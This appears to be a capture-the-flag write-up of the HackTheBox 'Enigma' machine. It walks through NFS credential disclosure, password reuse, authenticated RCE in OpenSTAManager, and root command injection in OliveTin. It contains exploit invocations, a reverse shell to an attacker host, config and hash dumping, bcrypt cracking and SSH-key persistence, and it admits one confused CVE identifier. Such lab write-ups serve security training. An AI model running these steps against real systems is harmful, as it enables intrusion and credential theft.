# HackTheBox — Enigma (NFS / Webmail / OpenSTAManager / OliveTin)

> **Disclaimer** — Educational writeup of a controlled lab environment (HackTheBox). The target IP has been replaced with `<TARGET_IP>`; 

> **Note:** this machine shares the name "Enigma" with another writeup in this repository, but it's a completely different target (different services, IP, and attack chain). This file was named `enigma-corp` to avoid confusion, based on the fictional company name ("Enigma Corp") referenced in the emails found during exploitation.

---

## Table of Contents

- [Overview](#overview)
- [Reconnaissance](#reconnaissance)
- [Port Analysis](#port-analysis)
- [RPC/NFS Enumeration](#rpcnfs-enumeration)
- [Mounting the NFS Share](#mounting-the-nfs-share)
- [Webmail Access — `kevin`](#webmail-access--kevin)
- [Password Reuse — Pivoting to `sarah`](#password-reuse--pivoting-to-sarah)
- [OpenSTAManager Credentials](#openstamanager-credentials)
- [Identifying the Vulnerability — CVE-2025-69212](#identifying-the-vulnerability--cve-2025-69212)
- [Exploitation — Command Execution and Reverse Shell](#exploitation--command-execution-and-reverse-shell)
- [Database Credentials](#database-credentials)
- [Cracking `haris`'s Hash](#cracking-hariss-hash)
- [User Flag](#user-flag)
- [Privilege Escalation Enumeration](#privilege-escalation-enumeration)
- [Identifying OliveTin](#identifying-olivetin)
- [SSH Tunneling to Reach OliveTin](#ssh-tunneling-to-reach-olivetin)
- [Privilege Escalation — Command Injection in OliveTin](#privilege-escalation--command-injection-in-olivetin)
- [Root Flag](#root-flag)
- [Lessons Learned](#lessons-learned)
- [Remediation](#remediation)
- [Tools Used](#tools-used)

---

## Overview

This Linux machine chains together **six distinct stages**, combining information disclosure, password reuse, an RCE CVE in an open-source CRM/ERP, and ends with the exploitation of a misconfigured task-automation panel (**OliveTin**):


| Stage | Vector |
|---|---|
| Information disclosure | Unrestricted NFS export, containing an onboarding document with credentials |
| Lateral pivot 1 | Password reuse between `****` and `****` |
| Lateral pivot 2 | `****`'s email reveals OpenSTAManager admin credentials |
| Initial access (RCE) | CVE-2025-69212 — remote command execution in OpenSTAManager |
| Pivot to a system user | DB credentials exposed in `config.inc.php` → `*****`'s hash cracked offline |
| Root privilege | Local OliveTin (port 1337) with command injection in an action parameter |

---

## Reconnaissance

```bash
nmap -Pn -sC -sV <TARGET_IP>
```

**Result (summarized):**

```text
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
110/tcp  open  pop3     Dovecot pop3d
111/tcp  open  rpcbind  2-4 (RPC #100000)
143/tcp  open  imap     Dovecot imapd (Ubuntu)
993/tcp  open  ssl/imap Dovecot imapd (Ubuntu)
995/tcp  open  ssl/pop3 Dovecot pop3d
2049/tcp open  nfs_acl  3 (RPC #100227)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

This range of services (POP3/IMAP webmail + NFS + a web server) suggests a typical small/medium business internal infrastructure, with several attack surfaces to investigate in parallel.

---

## Port Analysis

### Port 22 — SSH

Requires valid credentials. Kept in mind for a later stage.

### Port 80 — HTTP

```bash
echo '<TARGET_IP> enigma.htb' | sudo tee -a /etc/hosts
curl -I http://enigma.htb/
```

```text
HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
```

```bash
gobuster dir -u http://enigma.htb/ \
  -w ~/SecLists/Discovery/Web-Content/common.txt \
  -x php,zip,txt,js
```

**Result:** only `index.html` (Status 200) — a static page with no apparent dynamic functionality. No additional path of interest was found here.

### Ports 110/143/993/995 — POP3/IMAP (Dovecot)

```bash
nmap -sV -sC -p110 --script "pop3-capabilities,pop3-ntlm-info" <TARGET_IP>
```

```text
110/tcp open  pop3    Dovecot pop3d
|_pop3-capabilities: UIDL SASL STLS AUTH-RESP-CODE RESP-CODES TOP PIPELINING CAPA
```

Dovecot doesn't expose the exact version in its banner — a reasonable hardening practice, which forces identification of the version through other means (active fingerprinting, version-specific behavior) if one wants to exploit a known flaw. Worth noting for future reference: Dovecot has a history of relevant pre-authentication vulnerabilities (e.g., CVE-2019-11500, a POP3/IMAP overflow before authentication, fixed in version 2.3.7.2) — but without a confirmed version, this vector remains unclassified in this analysis.

An anonymous login attempt failed — valid credentials are required, which we don't yet have at this stage.

### Port 111 — RPCbind

Port `111` (TCP/UDP) is `rpcbind` (also known as *portmapper*), which maps RPC program numbers to dynamic network ports — typically associated with **NFS** services.

---

## RPC/NFS Enumeration

```bash
rpcinfo -p <TARGET_IP>
```

**Result (summarized):**

```text
 program vers proto   port
    100000    4   tcp    111  rpcbind
    100005    3   tcp  49551  mountd
    100003    3   tcp   2049  nfs
    100003    4   tcp   2049  nfs
    100227    3   tcp   2049  nfs_acl
    100021    4   tcp  33209  nlockmgr
```

> **Analysis:** the RPC service map is complete, with no firewall filtering on the high ephemeral ports — `mountd` and `nlockmgr` were both directly reached by `rpcinfo`. The combination of **NFSv3 and NFSv4** active, with multiple `mountd` versions (compatibility with older clients), and no additional risky services (no `ypserv`, `rexd`, `sadmin`), clearly points to **NFS** as the most promising attack path at this stage.

### Listing NFS exports

```bash
timeout 10 showmount -e <TARGET_IP>
```

```text
Exports list on <TARGET_IP>:
/srv/nfs/onboarding
```

This command checks which directories the remote NFS server is exporting, automatically terminating the attempt after 10 seconds.

---

## Mounting the NFS Share for mac

```bash
sudo mkdir -p /Volumes/nfs_share
sudo mount -t nfs -o resvport <TARGET_IP>:/srv/nfs/onboarding /Volumes/nfs_share
df -h /Volumes/nfs_share
```

Inside the share, the file **`New_Employee_Access.pdf`** was found, containing access credentials for a webmail portal:

```text
Webmail Access
URL: http://m******.enigma.htb
Username: k****
Password: E*********
```

---

## Webmail Access — `kevin`

```bash
echo '<TARGET_IP> m*****.enigma.htb' | sudo tee -a /etc/hosts
```

Logging in as `USER : k**** / PASSWORD : E*******`, a welcome email sent by S****, from the accounting department, was found, welcoming `k*****` to "Enigma Corp" (`S****@enigma.htb`).

---

## Password Reuse — Pivoting to `*****`

The email exchange between `k****` and `s****` raises a simple but often valid hypothesis in real-world environments: **if `s****` was hired through the same onboarding process and never changed her default-assigned password, the same credentials might work for her account too.**

### Validation test

```text
Username: s****
Password: E*******!  (the same as ****'s)
```

**The login succeeded**, confirming two process failures:

1. `S****` never changed the initial password assigned during onboarding.
2. The **onboarding procedure itself reuses the same password for every new employee** — a serious organizational security flaw (shared, predictable password), regardless of any technical vulnerability.

---

## OpenSTAManager Credentials

Inside `s****`'s mailbox, credentials for a second internal application's administrator account were found:

```text
URL: http://su*******_001.enigma.htb
Username: a****
Password: N***********....
```

```bash
echo '<TARGET_IP> su*******_001.enigma.htb' | sudo tee -a /etc/hosts
```

Authenticating with these credentials identified the running software: **OpenSTAManager**, an open-source CRM/ERP, version **2.9.8 (5ff39df9b)**.

---

## Identifying the Vulnerability — CVE-2025-69212

Further research confirmed that OpenSTAManager had several critical and high-severity CVEs disclosed in 2026, including unauthenticated privilege escalation, RCE, and SQL injection, affecting versions up to 2.10.1.

The installed version (2.9.8) corresponds to:

> **[CVE-2025-69212](https://github.com/BridgerAlderson/CVE-2025-69212-PoC)** — a vulnerability allowing **authenticated remote command execution** in OpenSTAManager, with a public PoC available on GitHub.

---

## Exploitation — Command Execution and Reverse Shell

### Getting the PoC

```bash
git clone https://github.com/BridgerAlderson/CVE-2025-69212-PoC.git
cd CVE-2025-69212-PoC
```

### Confirming command execution (no direct output returned)

```bash
python3 exploit.py -t http://su*******_001.enigma.htb -u a**** -p N********... --cmd "id"
```

**Result:**

```text
COMMAND EXECUTION
[*] Command: id
[*] Executing...
[*] Switched to working module: 15/19

uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

> The exploit internally tests several "modules" (gadgets/injection paths) until it finds one that works against the target instance — in this case, module `15/19` succeeded.

### Getting a full reverse shell

```bash
# listener on the attacking machine
nc -vnlp 4444
```

```bash
python3 exploit.py -t http://*********_001.enigma.htb -u a***** -p N*********... \
  --reverse-shell <ATTACKER_IP> 4444
```

**Result:** interactive shell received as `www-data`.

---

## Database Credentials

Exploring the application's files from the obtained shell, the database connection configuration file was found:

```bash
cat config.inc.php
```

```php
$db_host = 'localhost';
$db_username = 'b******';
$db_password = '******@9099';
$db_name = 'openstamanager';
```

### Connecting to the database

```bash
mysql -h 127.0.0.1 -u b***** -p'*******@9099'
```

```sql
show tables;
```

The database has the typical structure of an ERP (`an_*`, `co_*` tables, etc.). The table of immediate interest is the system users table:

```sql
select * from zz_users;
```

```text
+----+----------+--------------------------------------------------------------+-------------------+
| id | username | password                                                      | email             |
+----+----------+--------------------------------------------------------------+-------------------+
|  1 | a****   | $2y$10$******************************************************* | a*****@enigma.htb  |
|  2 | h***    | $2y$10$*****************************************************   | h****@enigma.htb  |
+----+----------+--------------------------------------------------------------+-------------------+
```

The user `h****` is particularly interesting — it suggests the existence of a **corresponding operating-system account** (distinct from `www-data`), which, if confirmed and the password is crackable, would allow a more stable access with regular user permissions (instead of the web service account).

---

## Cracking `haris`'s Hash

```bash
john --format=bcrypt --wordlist=rockyou.txt hash.txt
```

**Result:** password recovered in plain text: `b**********`.

---

## User Flag

From the already-existing shell as `www-data`:

```bash
su haris
# Password: b********
```

```bash
ls
# mail  user.txt

cat user.txt
```

**Result:** `*************************` *(instance-specific flag for this lab session)*

---

## Privilege Escalation Enumeration

```bash
id
# uid=1000(h****) gid=1000(h****) groups=1000(h***),100(u***s)

ss -tulpn
```

**Relevant result:**

```text
tcp   LISTEN 0      151        127.0.0.1:3306       0.0.0.0:*     (MySQL)
tcp   LISTEN 0      4096       127.0.0.1:1337       0.0.0.0:*     (??)
```

> **Critical finding:** besides MySQL (port 3306, already known), there's a service listening on **`127.0.0.1:1337`**. The fact that it's bound only to `127.0.0.1` means **only the machine itself can reach it directly** — exploiting this service will require a tunnel from the outside.

---

## Identifying OliveTin

```bash
curl http://127.0.0.1:1337
```

The response confirms it's **OliveTin**, a tool that exposes a web interface for running pre-configured shell scripts.

```bash
ps aux | grep -i olivetin
```

```text
root  1526  ...  /usr/local/bin/OliveTin
```

**OliveTin runs as root**, locally — if command injection is possible through its interface, the impact is direct full system privilege.

### Analyzing the configuration

```bash
cat /etc/OliveTin/config.yaml
```

```yaml
# docs: https://docs.olivetin.app/entities/intro.html
  - title: Backup Database
    id: backup_database
    icon: "⛁"
    shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
    popupOnStart: execution-dialog
    arguments:
      - name: db_user
        type: ascii_identifier
        default: backup_svc
      - name: db_pass
        type: password
      - name: db_name
        type: ascii_identifier
        default: production
```

> **The vulnerability, in simple terms:** the `shell` field builds a shell command through **direct interpolation** of the user-supplied parameters (`db_user`, `db_pass`, `db_name`) into a command string. The `db_pass` parameter is of type `password` — but OliveTin, by default, **does not sanitize that parameter's content against shell metacharacters** (quotes, `;`, `` ` ``, `$()`, etc.). This allows an attacker to inject quotes and additional commands inside the `db_pass` value, **escaping the expected context** (`-p'<password>'`) and executing **arbitrary commands**, with the privileges of the OliveTin process — that is, **root**.

---

## SSH Tunneling to Reach OliveTin

Since `h****` already has shell access (via `su`, obtained earlier), the next step is to make that access usable through direct SSH, in order to create a local tunnel to port 1337.

### Generating an SSH key pair

```bash
ssh-keygen -t ed25519 -f ./haris_key -N ""
```

### Adding the public key to the `haris` account (from the existing shell)

```bash
echo "ssh-ed25519 AAAA...rest_of_the_public_key... user@host" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
```

### Creating the tunnel from the local machine

```bash
chmod 600 ./haris_key
ssh -i ./haris_key -L 1337:127.0.0.1:1337 h***@<TARGET_IP>
```

### Confirming access to OliveTin through the tunnel

```bash
curl http://127.0.0.1:1337
```

---

## Privilege Escalation — Command Injection in OliveTin

> **Note on the CVE reference:** the original notes mention both `CVE-2026-27626` and the name of the PoC repository used, `CVE-2026-30225-OliveTin-RCE`. This discrepancy was not resolved in this analysis — the correct identifier should be confirmed against official sources (NVD/GitHub Security Advisories) before being cited as a definitive reference. What matters technically is the PoC actually used, described below.

### Getting the PoC

```bash
git clone https://github.com/hackerking24/CVE-2026-30225-OliveTin-RCE.git
cd CVE-2026-30225-OliveTin-RCE
```

### Running the exploit through the local tunnel

```bash
python3 exploit.py -u http://127.0.0.1:1337 exploit \
  --action backup_database \
  --set db_user=root \
  --set db_name=x \
  --inject db_pass \
  --quote single \
  --cmd 'cat /root/root.txt'
```

**What this command does:**

- `--action backup_database` selects the action configured in the `config.yaml` analyzed earlier.
- `--set db_user=root` and `--set db_name=x` fill in the "harmless" parameters with arbitrary values (not the injection vector).
- `--inject db_pass` tells the exploit that the `db_pass` parameter is the command injection point.
- `--quote single` instructs the exploit about the quoting style used in the `shell:` template (`-p'{{ db_pass }}'`), so it can correctly build the escape payload.
- `--cmd 'cat /root/root.txt'` is the arbitrary command to run, taking advantage of the password string escape.

---

## Root Flag

The exploit's output, after successful execution, includes the content of `/root/root.txt`, obtained with root privileges through the command injection in OliveTin.

---

## Lessons Learned

- **NFS with no IP/network access restriction** is a classic source of information disclosure — even seemingly administrative files (onboarding PDFs) can contain credentials.
- **Password reuse between accounts**, especially when assigned through a standardized onboarding process, is one of the simplest and most frequently overlooked forms of lateral movement — it doesn't depend on any technical flaw, only on a human process failure.
- **Outdated CRM/ERP software** (OpenSTAManager 2.9.8, in this case) remains a very common initial-access vector in enterprise environments — regularly updating these platforms is critical.
- **Database credentials in web application configuration files** (`config.inc.php`) are almost always the first place to check after gaining code execution in a PHP application.
- **Task-automation tools running as root** (OliveTin, in this case) that build shell commands through **string interpolation** instead of parameterized execution are an extremely common and dangerous privilege-escalation vector — any `password`/`text`-type parameter that isn't explicitly sanitized against shell metacharacters should be treated as potentially exploitable.
- **Services bound only to `127.0.0.1`** are not a sufficient defense on their own — any user with shell access (even unprivileged) can, through an SSH tunnel, reach those services as if they were local to the machine.

---

## Remediation

| Issue | Fix |
|---|---|
| Unrestricted NFS export | Restrict exports by IP/network (`/etc/exports` with `client_ip(options)`); never expose sensitive data (credentials) via NFS |
| Password reuse at onboarding | Force a password change on first login; never assign the same password to multiple users |
| Outdated OpenSTAManager | Upgrade to a patched version (post-2.10.1, confirming the specific fix for CVE-2025-69212) |
| Readable DB credentials in config file | Restrict read permissions on the configuration file to the web service user only; consider environment variables/secrets vaults |
| Command injection in OliveTin | Never interpolate user parameters directly into shell strings; use parameterized execution (argument arrays, not string concatenation) and strictly validate/sanitize all input, even in `password`-type fields |
| Root service reachable via tunneling | Apply the principle of least privilege even to "local-only" services; consider additional authentication for any admin panel, even one bound to `localhost` |

---

## Tools Used

- `nmap` — port and service reconnaissance
- `rpcinfo` / `showmount` / `mount` — NFS export enumeration and mounting
- `gobuster` — web directory enumeration
- Webmail (POP3/IMAP via Dovecot) — email access and reading
- Public exploit for CVE-2025-69212 (RCE in OpenSTAManager)
- `mysql` — accessing the application's database
- `john` (`--format=bcrypt`, `rockyou.txt`) — password hash cracking
- `ss` — local port/service enumeration
- `ssh-keygen` + SSH tunnel (`-L`) — reaching a service bound to `127.0.0.1`
- Public exploit for OliveTin RCE (command injection via action parameter)

---

